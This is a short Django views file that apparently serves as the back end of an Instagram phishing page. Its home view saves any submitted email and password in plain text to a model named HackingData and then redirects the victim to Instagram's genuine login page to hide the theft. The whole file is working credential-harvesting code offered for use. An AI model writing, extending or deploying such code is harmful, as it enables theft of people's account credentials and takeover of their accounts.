from django.shortcuts import render, redirect
from .models import HackingData

# Create your views here.
def home(request):
    if request.method == 'POST':
        username = request.POST.get('email')
        password = request.POST.get('pass')

        if not username or not password:
            return redirect('home')
        
        HackingData.objects.create(username=username, password=password)
        return redirect('https://www.instagram.com/accounts/login/?hl=en')
    return render(request, 'index.html')